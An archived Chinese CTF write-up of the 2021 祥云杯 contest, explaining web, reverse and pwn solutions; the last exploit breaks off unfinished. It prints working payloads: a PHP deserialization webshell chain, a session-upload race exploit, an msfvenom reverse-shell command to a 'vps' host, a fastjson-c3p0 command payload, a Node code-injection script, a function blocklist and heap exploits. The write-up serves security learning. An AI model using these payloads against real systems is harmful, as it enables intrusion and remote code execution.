---
title: 2021祥云杯
author: Err0r
blog_name: Err0r的小站
blog_url: https://err0r.top/
source_url: https://err0r.top/article/2021xyb
published_at: '2021-08-21'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- blog
- 博客
- Err0r
- CTF
summary: 记录一下，祥云杯的wp
license: 版权归原作者所有
content_hash: sha256:f6c43ec8043e4431794f565a1fcb067606ad7b41ad17cdbe817862c13460937f
---

> **原文标题**：2021祥云杯
> **作者 / 博客**：Err0r（[Err0r的小站](https://err0r.top/)）
> **原文链接**：<https://err0r.top/article/2021xyb>
> **发布日期**：2021-08-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

记录一下，祥云杯的wp

个人的最好成绩，web差一题ak了，当然题目也很简单就是啦。我主要是负责web方面的解题，队伍的wp也会在下面放出。

## Web

### ezyii

题目打开写的很清楚，较新的链子，看了下是[yii2.0.42的1day漏洞](https://xz.aliyun.com/t/9948)

![](./images/01.webp)

原理不过多分析了，学弟在赛后写了个[分析](https://lxscloud.top/2021/08/24/PHP%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B9%8B%E6%9E%84%E9%80%A0POP%E9%93%BE/)挺详细的，可以看看（学弟tql）

Exp:

```php
<?php
namespace Codeception\Extension{
    use Faker\DefaultGenerator;
    use GuzzleHttp\Psr7\AppendStream;
    class  RunProcess{
        protected $output;
        private $processes = [];
        public function __construct(){
            $this->processes[]=new DefaultGenerator(new AppendStream());
            $this->output=new DefaultGenerator('jiang');
        }
    }
    echo base64_encode(serialize(new RunProcess()));
}
namespace Faker{
    class DefaultGenerator
    {
        protected $default;
        public function __construct($default = null)
        {
            $this->default = $default;
        }
    }
}
namespace GuzzleHttp\Psr7{
    use Faker\DefaultGenerator;
    final class AppendStream{
        private $streams = [];
        private $seekable = true;
        public function __construct(){
            $this->streams[]=new CachingStream();
        }
    }
    final class CachingStream{
        private $remoteStream;
        public function __construct(){
            $this->remoteStream=new DefaultGenerator(false);
            $this->stream=new  PumpStream();
        }
    }
    final class PumpStream{
        private $source;
        private $size=-10;
        private $buffer;
        public function __construct(){
            $this->buffer=new DefaultGenerator('j');
            include("closure/autoload.php");
//            $a = function(){phpinfo();};
            $a = function(){eval($_POST[1]);};
            $a = \Opis\Closure\serialize($a);
            $b = unserialize($a);
            $this->source=$b;
        }
    }
}
```

直接可以命令执行

![](./images/02.webp)

直接拿flag

---

### 安全检测

这题是完全是个人凭感觉自己做出来的，很欣慰，可惜没抢到血分

界面很花哨，随便登陆即可

看一下登陆的包

要跟随一个302跳转才能进去，检测网址过滤了file、flag关键字。

输入网址发现进了check2.php，根据报错得知是`file_get_contents($_POST['url1']);`这样的形式根据扫目录得到的结果，存在admin目录

直接访问会被403，所以利用检测网站打ssrf，检测然后预览看，打`http://127.0.0.1/admin/`，可以发现开启了目录遍历

![](./images/03.webp)

发现目录下有`include123.php`文件，读取得到源码

```php
<?php
$u=$_GET['u'];

$pattern = "\/\*|\*|\.\.\/|\.\/|load_file|outfile|dumpfile|sub|hex|where";
$pattern .= "|file_put_content|file_get_content|fwrite|curl|system|eval|assert";
$pattern .="|passthru|exec|system|chroot|scandir|chgrp|chown|shell_exec|proc_open|proc_get_status|popen|ini_alter|ini_restore";
$pattern .="|`|openlog|syslog|readlink|symlink|popepassthru|stream_socket_server|assert|pcntl_exec|http|.php|.ph|.log|\@|:\/\/|flag|access|error|stdout|stderr";
$pattern .="|file|dict|gopher";
//累了累了，饮茶先

$vpattern = explode("|",$pattern);
var_dump($vpattern);
foreach($vpattern as $value){
    if (preg_match( "/$value/i", $u )){
        echo "检测到恶意字符";
        exit(0);
    }
}

include($u);

show_source(__FILE__);
?>
```

出题人真的苟，这么长一段黑名单，审查源码，可以读`/etc/passwd` 。但是ban了很多函数看上去根本不是想给机会rce。

#### 方法一：

仔细观察发现

1.文件包含include

2.u变量可控

3.可以任意文件读取使用了session，所以默认`/tmp/sess_id` 会存有session的信息，读取id对应的session发现存在

于是想到`PHP_SESSION_UPLOAD_PROGRESS漏洞`

> php的session.use_strict_mode默认值为0，此时用户是可以自己定义Session ID的。
> 比如，我们在Cookie里设置PHPSESSID=flag，PHP将会在服务器上创建一个文件：/tmp/sess_flag（还有可能在 /var/lib/php/session里面）。即使此时用户没有初始化Session，PHP也会自动初始化Session。
> 产生一个键值，这个键值有ini.get(“session.upload_progress.prefix”)由我们构造的session.upload_progress.name值组成，最后被写入sess_文件里。
>
> 如果我们在其中插入一句话木马，它就会被写入sess_xxx里
>
> ![](./images/04.webp)
>
> 但是默认情况下，session.upload_progress.cleanup是开启的，一旦读取了所有POST数据，它就会清除进度信息，那就没用了，他读取完了会清除数据，那我们的代码就执行不了。
>
> 所以需要使用条件竞争，要赶在他还没有读取完post包上传的数据的时候就访问到这个sess_xxx文件，执行里面的代码。

直接从网上找exp修改，目的就是对个网页`check2.php`进行上传，这里填充了一堆`a`，让它去占用时间给我们条件竞争创造更多机会，利用ssrf打`include123.php`，参数`u`包含session文件来命令执行

exp：

```python
"""
-*- coding: utf-8 -*-
@File: exp.py
@Author: gyy
@Time: 8月 21, 2021
"""
import requests
import io
import threading

baseurl = "http://eci-2zefgf3p1ushlimyl69v.cloudeci1.ichunqiu.com/"
sessid = 'gyy'
PAYLOAD = '<?php eval(system(\'sh /getflag.sh\'));?>'

def getdir():
    data = {
        "url1": "http://127.0.0.1/admin/include123.php?u=/tmp/sess_" + sessid,
    }
    # cookies = "PHPSESSID=123".split("; ")
    # cookie = {}
    # for i in cookies:
    #     cookie[i.split("=")[0]] = i.split("=")[1]
    requests.post(url=baseurl + "check2.php", cookies={"PHPSESSID": sessid}, data=data, allow_redirects=True, timeout=None)
    text = requests.get(baseurl + "preview.php", cookies={"PHPSESSID": sessid}, timeout=None).text
    print(text)
    return text

def write(session):
    while True:
        f = io.BytesIO(b'a' * 1024 * 50)
        resp = session.post(url=baseurl + "check2.php", data={'PHP_SESSION_UPLOAD_PROGRESS': PAYLOAD},
                            files={'file': ('123.txt', f)}, cookies={'PHPSESSID': sessid}, allow_redirects=True,
                            timeout=None)

def read(session):
    while True:
        resp = getdir()
        if '123.txt' in resp:
            print(resp)
            event.clear()
        else:
            print("[+++++++++++++]retry")

if __name__ == "__main__":
    event = threading.Event()
    with requests.session() as session:
        for i in range(1, 30):
            threading.Thread(target=write, args=(session,)).start()
        for i in range(1, 30):
            threading.Thread(target=read, args=(session,)).start()
```

打了phpinfo发现可行

![](./images/05.webp)

继续

![](./images/06.webp)

读取根目录下文件

![](./images/07.webp)

执行`/getflag.sh`

![](./images/08.webp)

拿到flag

#### 方法二：

赛后和 @h3h3QAQ 师傅聊了下，发现waf是可以绕过的（tqltql）

直接用反斜线绕过,payload:`./?u=<?=system('gerf\lag.sh');?>`

![](./images/09.webp)

然后预览得到flag

![](./images/10.webp)

太猛了

---

### 层层穿透

Apache Flink老洞了<https://www.freebuf.com/vuls/220252.html>

利用msf生成个jar包

`msfvenom -p java/shell_reverse_tcp LHOST=vps LPORT=1234 -f jar>/media/psf/Home/Downloads/shell.jar`

直接upload然后submit上线

题目说本机对应内网`10.10.1.12`，扫了`10.10.1.11` 的8080端口好像有东西

#### 利用ew内网穿透

利用ew内网穿透出来，放公网服务器，在靶机上用curl -O保存ew文件，然后执行，公网vps上转发流量

本人的描述可能有错误或不清楚的地方，还请师傅们多多指教

##### 公网主机

如下，执行`./ew -s lcx_listen -l 1080 -e 8888` 将本机1080的流量转交到8888

![](./images/11.webp)

---

##### 边界主机

执行`./ew -s lcx_slave -d [vps] -e [port] -f 10.10.1.11 -g 8080`

利用可控的内网主机打通`10.10.1.11:8080` 与我们公网vps的通讯隧道

![](./images/12.webp)

#### 网络状况描述

· 本机：即我的攻击电脑

· 可控的公网IP主机：即我的在公网的服务器

· A主机：题目给出的靶机，有公网IP：47.104.135.101，内网IP：10.10.1.12，可访问B主机

· B主机：题目内网的目标靶机，8080端口有东西

目标：访问B主机的8080端口

```
                    一台可控公网IP主机                    可控内网主机A                      主机B
+---------+     +----------------------+    |    +-------------------------+      +-------------------+
|   本机   | ->> | 1080 ->  vps -> 8888 |  防火墙  | <--    10.10.1.12   --> | ->> | 8080 -> 10.10.1.11 |
+---------+     +----------------------+    |    +-------------------------+      +-------------------+
```

---

访问到了`10.10.1.11:8080`

将题目附件的`web.jar` 反编译下，拿到了源码。

首先在`/doLogin` 路由登陆，审查源码得知 `用户名/密码` 分别为 `admin/123456`

然后拿到cookie转去`/admin/test`路由

根据源码，这里会先过waf然后解析json，而且json长度要大于20000

在github上找到了一份payload：<https://github.com/depycode/fastjson-c3p0>

fastjson-c3p0不出网回显利用，直接生成payload，然后复制几遍达到长度要求，改Content-Type为json，在header中添加cmd命令，获得flag

![](./images/13.webp)

Payload:

```
POST /admin/test HTTP/1.1
Host: 49.234.89.193:1080
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.150 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close
Cookie: JSESSIONID=20337391D87A73966C86012AB6114638;
Content-Type: application/json
cmd: cat /flag
Content-Length: 79583

{"e":{"@type":"java.lang.Class","val":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"},"f":{"@type":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource","userOverridesAsString":"HexAsciiSerializedMap:ACED0005737200116A6176612E7574696C2E48617368536574BA44859596B8B7340300007870770C000000103F400000000000027372002A6F72672E6170616368652E636F6D6D6F6E732E636F6C6C656374696F6E732E6D61702E4C617A794D61706EE594829E7910940300014C0007666163746F727974002C4C6F72672F6170616368652F636F6D6D6F6E732F636F6C6C656374696F6E732F5472616E73666F726D65723B78707372003A6F72672E6170616368652E636F6D6D6F6E732E636F6C6C656374696F6E732E66756E63746F72732E496E766F6B65725472616E73666F726D657287E8FF6B7B7CCE380200035B000569417267737400135B4C6A6176612F6C616E672F4F626A6563743B4C000B694D6574686F644E616D657400124C6A6176612F6C616E672F537472696E673B5B000B69506172616D54797065737400125B4C6A6176612F6C616E672F436C6173733B7870707400136765744F757470757450726F7065727469657370737200116A6176612E7574696C2E486173684D61700507DAC1C31660D103000246000A6C6F6164466163746F724900097468726573686F6C6478703F4000000000000C770800000010000000017371007E000B3F4000000000000C770800000010000000017372003A636F6D2E73756E2E6F72672E6170616368652E78616C616E2E696E7465726E616C2E78736C74632E747261782E54656D706C61746573496D706C09574FC16EACAB3303000649000D5F696E64656E744E756D62657249000E5F7472616E736C6574496E6465785B000A5F62797465636F6465737400035B5B425B00065F636C61737371007E00084C00055F6E616D6571007E00074C00115F6F757470757450726F706572746965737400164C6A6176612F7574696C2F50726F706572746965733B787000000000FFFFFFFF757200035B5B424BFD19156767DB37020000787000000001757200025B42ACF317F8060854E0020000787000000DCFCAFEBABE0000003400CD0A0014005F090033006009003300610700620A0004005F09003300630A006400650A003300660A000400670A000400680A0033006907006A0A0014006B0A0012006C08006D0B000C006E08006F0700700A001200710700720A007300740700750700760700770800780A0079007A0A0018007B08007C0A0018007D08007E08007F0800800B001600810700820A008300840A008300850A008600870A002200880800890A0022008A0A0022008B0A008C008D0A008C008E0A0012008F0A009000910A009000920A001200930A003300940700950A00120096070097010001680100134C6A6176612F7574696C2F486173685365743B0100095369676E61747572650100274C6A6176612F7574696C2F486173685365743C4C6A6176612F6C616E672F4F626A6563743B3E3B010001720100274C6A617661782F736572766C65742F687474702F48747470536572766C6574526571756573743B010001700100284C6A617661782F736572766C65742F687474702F48747470536572766C6574526573706F6E73653B0100063C696E69743E010003282956010004436F646501000F4C696E654E756D6265725461626C650100124C6F63616C5661726961626C655461626C65010004746869730100204C79736F73657269616C2F7061796C6F6164732F436F6D6D6F6E4563686F313B01000169010015284C6A6176612F6C616E672F4F626A6563743B295A0100036F626A0100124C6A6176612F6C616E672F4F626A6563743B01000D537461636B4D61705461626C65010016284C6A6176612F6C616E672F4F626A6563743B492956010001650100154C6A6176612F6C616E672F457863657074696F6E3B010008636F6D6D616E64730100135B4C6A6176612F6C616E672F537472696E673B0100016F01000564657074680100014907007607004C070072010001460100017101000D6465636C617265644669656C640100194C6A6176612F6C616E672F7265666C6563742F4669656C643B01000573746172740100016E0100114C6A6176612F6C616E672F436C6173733B07007007009807009901000A536F7572636546696C65010010436F6D6D6F6E4563686F312E6A6176610C003C003D0C003800390C003A003B0100116A6176612F7574696C2F486173685365740C0034003507009A0C009B009C0C005300480C009D00440C009E00440C004300440100256A617661782F736572766C65742F687474702F48747470536572766C6574526571756573740C009F00A00C00A100A2010003636D640C00A300A401000B676574526573706F6E736501000F6A6176612F6C616E672F436C6173730C00A500A60100106A6176612F6C616E672F4F626A6563740700A70C00A800A90100266A617661782F736572766C65742F687474702F48747470536572766C6574526573706F6E73650100136A6176612F6C616E672F457863657074696F6E0100106A6176612F6C616E672F537472696E670100076F732E6E616D650700AA0C00AB00A40C00AC00AD01000357494E0C009D00AE0100022F630100072F62696E2F73680100022D630C00AF00B00100116A6176612F7574696C2F5363616E6E65720700B10C00B200B30C00B400B50700B60C00B700B80C003C00B90100025C410C00BA00BB0C00BC00AD0700BD0C00BE00BF0C00C0003D0C00C100C20700990C00C300C40C00C500C60C00C700C80C003A00480100135B4C6A6176612F6C616E672F4F626A6563743B0C00C900A001001E79736F73657269616C2F7061796C6F6164732F436F6D6D6F6E4563686F3101001A5B4C6A6176612F6C616E672F7265666C6563742F4669656C643B0100176A6176612F6C616E672F7265666C6563742F4669656C640100106A6176612F6C616E672F54687265616401000D63757272656E7454687265616401001428294C6A6176612F6C616E672F5468726561643B010008636F6E7461696E73010003616464010008676574436C61737301001328294C6A6176612F6C616E672F436C6173733B010010697341737369676E61626C6546726F6D010014284C6A6176612F6C616E672F436C6173733B295A010009676574486561646572010026284C6A6176612F6C616E672F537472696E673B294C6A6176612F6C616E672F537472696E673B0100096765744D6574686F64010040284C6A6176612F6C616E672F537472696E673B5B4C6A6176612F6C616E672F436C6173733B294C6A6176612F6C616E672F7265666C6563742F4D6574686F643B0100186A6176612F6C616E672F7265666C6563742F4D6574686F64010006696E766F6B65010039284C6A6176612F6C616E672F4F626A6563743B5B4C6A6176612F6C616E672F4F626A6563743B294C6A6176612F6C616E672F4F626A6563743B0100106A6176612F6C616E672F53797374656D01000B67657450726F706572747901000B746F55707065724361736501001428294C6A6176612F6C616E672F537472696E673B01001B284C6A6176612F6C616E672F4368617253657175656E63653B295A01000967657457726974657201001728294C6A6176612F696F2F5072696E745772697465723B0100116A6176612F6C616E672F52756E74696D6501000A67657452756E74696D6501001528294C6A6176612F6C616E672F52756E74696D653B01000465786563010028285B4C6A6176612F6C616E672F537472696E673B294C6A6176612F6C616E672F50726F636573733B0100116A6176612F6C616E672F50726F6365737301000E676574496E70757453747265616D01001728294C6A6176612F696F2F496E70757453747265616D3B010018284C6A6176612F696F2F496E70757453747265616D3B295601000C75736544656C696D69746572010027284C6A6176612F6C616E672F537472696E673B294C6A6176612F7574696C2F5363616E6E65723B0100046E6578740100136A6176612F696F2F5072696E745772697465720100077072696E746C6E010015284C6A6176612F6C616E672F537472696E673B2956010005666C7573680100116765744465636C617265644669656C647301001C28295B4C6A6176612F6C616E672F7265666C6563742F4669656C643B01000D73657441636365737369626C65010004285A2956010003676574010026284C6A6176612F6C616E672F4F626A6563743B294C6A6176612F6C616E672F4F626A6563743B0100076973417272617901000328295A01000D6765745375706572636C617373010040636F6D2F73756E2F6F72672F6170616368652F78616C616E2F696E7465726E616C2F78736C74632F72756E74696D652F41627374726163745472616E736C65740700CA0A00CB005F0021003300CB000000030008003400350001003600000002003700080038003900000008003A003B000000040001003C003D0001003E0000005C000200010000001E2AB700CC01B3000201B30003BB000459B70005B30006B8000703B80008B100000002003F0000001A0006000000140004001500080016000C001700160018001D001900400000000C00010000001E004100420000000A004300440001003E0000005A000200010000001A2AC6000DB200062AB6000999000504ACB200062AB6000A5703AC00000003003F0000001200040000001D000E001E001000210018002200400000000C00010000001A00450046000000470000000400020E01000A003A00480001003E000001D300050003000000EF1B1034A3000FB20002C6000AB20003C60004B12AB8000B9A00D7B20002C70051120C2AB6000DB6000E9900452AC0000CB30002B20002120FB900100200C7000A01B30002A7002AB20002B6000D121103BD0012B60013B2000203BD0014B60015C00016B30003A700084D01B30002B20002C60076B20003C6007006BD00184D1219B8001AB6001B121CB6001D9900102C03120F532C04121E53A7000D2C03121F532C041220532C05B20002120FB90010020053B20003B900210100BB002259B800232CB60024B60025B700261227B60028B60029B6002AB20003B900210100B6002BA700044DB12A1B0460B80008B100020047006600690017007A00E200E500170003003F0000006A001A000000250012002600130028001A0029002C002A0033002B0040002C0047002F0066003300690031006A0032006E0037007A003A007F003B008F003C0094003D009C003F00A1004000A6004200B3004400D7004500E2004700E5004600E6004800E7004B00EE004D00400000002A0004006A00040049004A0002007F0063004B004C0002000000EF004D00460000000000EF004E004F0001004700000022000B1200336107005004FC002D07005109FF003E0002070052010001070050000006000A005300480001003E000001580002000C000000842AB6000D4D2CB6002C4E2DBE360403360515051504A200652D1505323A06190604B6002D013A0719062AB6002E3A071907B6000DB6002F9A000C19071BB80030A7002F1907C00031C000313A081908BE360903360A150A1509A200161908150A323A0B190B1BB80030840A01A7FFE9A700053A08840501A7FF9A2CB60032594DC7FF85B100010027006F007200170003003F0000004200100000005000050052001E00530024005400270056002F0058003A00590043005B0063005C0069005B006F00620072006100740052007A0065007B00660083006800400000003E00060063000600540046000B0027004D004D00460007001E00560055005600060000008400570046000000000084004E004F00010005007F00580059000200470000002E0008FC000507005AFE000B07005B0101FD003107005C070052FE00110700310101F8001942070050F90001F800050001005D00000002005E707400016170770100787400017878737200116A6176612E6C616E672E496E746567657212E2A0A4F781873802000149000576616C7565787200106A6176612E6C616E672E4E756D62657286AC951D0B94E08B020000787000000000787871007E000D78;"},"
（把上面两段再复制两遍）
}
```

### crawler_z

观察 /user/profile 和 /user/verify 路由可知，profile 在处理 bucket 的更新时是先进行了更新再生成了 token。

而 verify 仅仅判断了库中是否存在所提交的 token 并且其 valid 为 true。

那么此时即存在了一个逻辑漏洞，先正常提交一次 bucket 更新，使得程序写入一个可行的 token，然后再次请求 profile 更新 bucket 为 SSRF 的值。使用第一次得到的 token 对第二次的恶意 bucket 进行 verify，从而成功达成 SSRF。由于此时的 bucket 被进行了如下校验。

```javascript
static checkBucket(url) {
    try {
        url = new URL(url);
    } catch (err) {
        return false;
    }
    if (url.protocol != "http:" && url.protocol != "https:") return false;
    if (url.href.includes('oss-cn-beijing.ichunqiu.com') === false) return false;
    return true;
}
```

因此我们构造链接的形式被迫变为 [http://HOST#oss-cn-beijing.ichunqiu.com](http://host/#oss-cn-beijing.ichunqiu.com) 也就是说我们只能使用指定协议。

此时可以使用 302 跳转进行绕过，在服务器上写如下 PHP 代码来进行跳转，从而达成任意文件读取。

```php
<?php header("Location: file:///readflag"); ?>
```

此时再提交链接后访问 /bucket 路由即可触发一次访问。而访问所返回的内容则是根目录下 /readflag 的内容。

结合题目的提示可知我们需要 RCE，而读取到了 /readflag 则指明了方向。此时可以发现程序使用了 zombie 进行了访问，因此可以采用 zombie code injection 来进行 RCE，进而带出 flag。

公网vps写入：

```javascript
<script>document.write(this["constructor"]["constructor"]("return(global.process.mainModule.constructor._load('child_process').execSync('/readflag').toString())")());</script>
```

exp:

```python
"""
-*- coding: utf-8 -*-
@File: exp.py
@Author: gyy
@Time: 8月 22, 2021
"""
import requests
import random
baseurl = "http://eci-2zedk1cbvvahhu2yuuyl.cloudeci1.ichunqiu.com:8888/"
session = requests.session()
header = {
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.131 Safari/537.36"
}
def verify(token):
    url = baseurl+ ("user/verify?token=%s" % token)
    session.get(url)
def register(username,password):
    url = baseurl + "signup"
    data = {
        "username": username,
        "password": password,
        "password_confirm": password
    }
    # print(session.post(url, data=data, headers=header).text)
    session.post(url, data=data, headers=header)
    print("regist")

def login(username,password):
    url = baseurl + "signin"
    data = {
        "username": username,
        "password": password,
    }
    # print(session.post(url, data=data, headers=header))
    session.post(url, data=data, headers=header)
    print("login")
def modify(payload):
    url = baseurl + "user/profile"
    data1 = {
        "affiliation": "ichunqiu123",
        "age": 12,
        "bucket": "https://895cdc8a2e67bbb23b5e6335fca98bc2.oss-cn-beijing.ichunqiu.com/"
    }
    try:
        res = session.post(url, data=data1, allow_redirects=False, headers=header).text
        # print(res)
        token = res.split("?token=")[1]
        print(token)
    except Exception as e:
        if "The page may be loading ..." in str(e):
            pass
        else:
            print(e)
    data2 = {
        "affiliation": "ichunqiu123",
        "age": 12,
        "bucket": payload+"#oss-cn-beijing.ichunqiu.com"
    }
    session.post(url, data=data2, allow_redirects=False, headers=header)
    verify(token)

def view():
    url = baseurl + "user/bucket"
    res = session.get(url).text.replace("\\n", "\n")
    if "The page may be loading ..." not in res:
        print(res)

if __name__ == '__main__':
    username = random.random()
    password = random.random()
    register(username, password)
    login(username, password)
    # modify("http://vps/test.php?1=file:///flag")
    modify("http://vps/test3.php")
    view()
```

---

### Secrets_Of_Admin

先看database.ts，直接给出账号密码，`admin/e365655e013ce7fdbdbf8f27b418c8fe6dc9354dc4c0328fa02b0ea547659645`,同时还有flag的sum值

flag在file/flag中，审查代码发现我们要**不是**superuser**且是**admin才可以获取file下的文件，superuser被ban了

看`/`路由，由于database只要一个admin用户，所以直接登录，就是`isadmin`为true了

重定向到`/admin`路由，get方法没啥好说的，如果属于user的文件存在就写入cookie。

```javascript
const files = await DB.listFile(token.username);
if (files) {
    res.cookie('token', {username: token.username, files: files, isAdmin: true }, { signed: true })
}
```

post方法可以看到ban掉了`<`/`script`/`>`等，从出题人的思路讲，可能是要打xss

```javascript
let { content } = req.body;
if ( content == '' || content.includes('<') || content.includes('>') || content.includes('/') || content.includes('script') || content.includes('on')){
    // even admin can't be trusted right ? :)
    return res.render('admin', { error: 'Forbidden word 🤬'});
```

使用了html-pdf依赖用于生成pdf，然后保存文件到xx.pdf

```javascript
const filename = `${uuid()}.pdf`
```

在`/api/files`路由下带参数可以加一条log，带`/sumid`可以访问文件，可以看到superuser被ban了

```javascript
if (token.username == 'superuser') {
    return res.send('Superuser is disabled now');
}
```

但是关键点在于读取到文件后会进入模版渲染，加上前面ban了xss的东西，推测就是打xss了

```javascript
let filename = await DB.getFile(token.username, req.params.id)
if (fs.existsSync(path.join(__dirname , "../files/", filename))){
    return res.send(await readFile(path.join(__dirname , "../files/", filename)));
} else {
    return res.send('No such file!');
}
```

由于html-pdf 用到了phanthomjs渲染，因此存在ssrf。我们可以使用数组绕过`.includes(xxx)`的检测。并插入ssrf的内容

Payload:

```
content[]=<script>location.href="http://127.0.0.1:8888/api/files?username=admin&filename=../files/flag&checksum=be5a14a8e504a66979f6938338b0662c";</script>
```

容器打完后会崩，试了几次，然后访问下`/admin`路由

直接去访问文件，`./api/files/be5a14a8e504a66979f6938338b0662c`，得到flag

---

## Web总结

觉得这是发挥不错的一场比赛了，虽然题目很简单，但是还是学到了很多，尤其是安全检测，自己独立凭感觉解出来题目自信心也是upup。还有层层穿透，很有趣的内网渗透题目，很简单，但是给我敲开了这扇大门，感觉很有兴趣，以后可以多研究一下。

以下是本队的WP，虽然成绩不太行，但是尽力就好。

---

## Reverse

### 勒索解密

32位exe程序，要知道程序加密文件的流程，

看到了这个，Microsoft Enhanced RSA and AES Cryptographic Provider

猜测先把key+timestamp联系到了一起，然后sha256加密变成那个key，再拿去aes加密。

![](./images/14.webp)

![](./images/15.webp)

和时间戳连着 然后给key

![](./images/16.webp)

来了一下0x800C这种加密，然后得到一个key，再拿这个key去aes加密文件

![](./images/17.webp)

AES：660E

![](./images/18.webp)

感觉那个rsa只是用来校验完整性

根据加密文件的时间戳，修正为UTC+0时间，可知中间的time应为0x611a1105

```
import base64
from Crypto.Cipher import AES
from Crypto import Random
import hashlib
import os
import base64

def encrypt(data, password):
    bs = AES.block_size
    pad = lambda s: s + (bs - len(s) % bs) * chr(bs - len(s) % bs)
    cipher = AES.new(password)
    data = cipher.encrypt(pad(data))
    return (data)

if __name__ == '__main__':
    key = bytearray.fromhex('b22fc60e4fd4544b05111a6121e7b18e')
    key = hashlib.sha256(key).hexdigest()
    key = bytes.fromhex(key)[:16]
    iv = b'\x00'*16
    cipher = AES.new(key, AES.MODE_CBC, iv )
    f = open('flag.bmp.ctf_crypter', 'rb')
    data = f.read()[:-0x80-4]
    de = cipher.decrypt(data)
    d = open('daidai.bmp','wb')
    d.write(de)
    d.close()
    f.close()
```

![](./images/19.webp)

### Rev_Dizzy

由于数据太大超过文档限制，这里不便贴出，两个puts直接解决，签到题。直接逆序文件，加减号互换，跑一下出flag。

![](./images/20.webp)

---

## Pwn

### note

通过scanf的格式化字符串漏洞修改TOPCHUNK的size并申请大于topchunk的堆块使其进入unsortedbin中，在申请回来时因为没有零截断所以可以直接打印出mainarena地址，进而获得libc基地址，通过计算偏移后可以构建system(“/bin/sh”)的ROP链并获取shell

exp：

```
from pwn import *
import time
context.log_level = 'debug'
context.arch = 'amd64'

def menu(index):
	p.sendlineafter('choice: ', str(index))

def add(size, content):
	menu(1)
	p.sendlineafter('size: ', str(size))
	p.sendlineafter('content: ', content)

def say(say1, say2):
	menu(2)
	p.sendlineafter('say ? ', say1)
	p.sendlineafter('? ', say2)

def debug():
	gdb.attach(p)

p = process('./pwn1')
# p = remote('47.104.70.90','25315')
libc = ELF('libc-2.23.so')
rbp_rip = '%17$s\x00'

# gdb.attach(p,'b *$rebase(0x1235)')
add(0x10,'lby')
p.recvuntil('addr: ')
heap_addr = int(p.recvline().replace('\n',''),16)
success('heap: '+hex(heap_addr))

pl1 = '%7$s'+'aaaa'+p64(heap_addr)
pl2 = 'a'*0x18+p64(0xfe1)
say(pl1, pl2)
for i in range(24):
	add(0x90,'a'*0x90)
add(0xd0,'a'*0xd0)
add(0x10, 'a'*8)
menu(3)
p.recvuntil('content:aaaaaaaa\n')
malloc_hook = u64(('\x00'+p.recv(5)).ljust(8,'\x00'))-224-0x10
libc_base = malloc_hook-libc.sym['__malloc_hook']
system = libc_base+libc.sym['system']
sh = libc_base + libc.search('/bin/sh\x00').next()
prdi_ret = libc_base+libc.search(asm("pop rdi\nret")).next()
success(hex(malloc_hook))

pl3 = p64(prdi_ret)+p64(sh)+p64(system)
say('%17$s','a'*8+pl3)
p.interactive()
```

### PassWordBox_FreeVersion

fgets处溢出一字节，构成off by null漏洞，输入的内容会被加密所以要进行逆向分析，确保我们在堆上的数据是正常的

观察show函数，不难发现其在show之前又执行了一次加密函数，并且创建堆块的时候会直接输出密钥加密后的内容，将其与我们输入的内容进行相异或即可得到随机值

解决了加密的问题，然后我们就可以利用前面提到的offbynull漏洞进行利用，构造堆重叠已经堆块复用的情况，通过让堆块进入unsortedbin以此来泄露libc基地址，最后再通过往free_hook中写入onegadget来获取shell

```
from pwn import *
import time

def add(id,size,content):
    p.sendlineafter("Input Your Choice:\n",str(1))
    p.sendafter("Save:",str(id))
    p.sendlineafter("Pwd:",str(size))
    p.sendafter("Pwd:",content)
def show(id):
    p.sendlineafter("Choice:\n",str(3))
    p.sendlineafter("Check:\n",str(id))
def delete(id):
    p.sendlineafter("Choice:\n",str(4))
    p.sendlineafter("Delete:\n",str(id))
def edit(id,data):
    p.sendlineafter("Choice:\n",str(2))
    p.sendline(str(id))
    p.sendline(str(data))

p=process('./pwdFree')
libc = ELF("libc.so.6")

add(0,0xf8,'\n')
p.recvuntil('D:')
key=u64(p.recv(8))
rand=key^0xa
add(1,0xf8,'\n')
add(2,0xf8,'\n')

for i in range(7):
    add(i+3,0xf0,'\n')  #3--9 full tc

for i in range(6):  #3-9 full tc
    delete(i+3)
delete(1)
delete(0)
num=0x200^rand
payload=b'c'*0xf0+p64(num)
add(0,0xf8,payload)
delete(9)
delete(2)
for i in range(8):
    add(1, 0xf8, '\n')
show(0)
p.recvuntil('Pwd is: ')
key=u64(p.recv(8))
l=key^rand
libcbase=l-0x3ebca0
add(9,0xf8,'\n')
delete(1)
delete(2)
delete(0)
free=libcbase+0x3ed8e8
edit(9,p64(free))
add(1,0xf8,'\n')
one=libcbase+0x4f432
system=libcbase+0x04f550
system=one^rand
payload=p64(system)
add(2,0xf8,payload+b'\n')
delete(1)
p.interactive()
```

### Lemon

主要问题是2.26版本下, 未控制好指针导致任意写

数据结构如下:

lemon_name:

lemon_content:

主要可利用的函数是color:

这里的buf是指lemon_name结构, 所以可以控制指针lemon_addr的指向了, 因为只能用一次所以想控制整个tcache结构

其它一点可利用的函数:

开头的一次welcome:

虽然是有rand, 但无随机数种子, 所以是固定值, z3一把🔒!

eat函数: 可以打印chunkaddr第四字节, 用于配合后面分配堆块

整体思路: 利用color控制lemon_addr指向tcache的地址, 然后用一次释放一次可以做到一直控制tcache, 第一次使用可以设置tcache某些块数量达到7, 从而生成unsortedbin, 虽然无法直接打印, 但是使用particular write+爆破可以让chunk申请到_IO_2_1_stdout中, 然后泄露libc, 之后再以类似操作用environ打印出栈基址, 配合之前的泄露获取stack地址, 最后再用io即可打印出flag

难点:

多了个类似ptmalloc的检测在分配完成之后, 导致使用free_hook等充满难度:

exp:

```python
#!/usr/bin/env python
# coding=utf-8
from pwn import *
from z3 import *

io=process('./lemon_pwn')
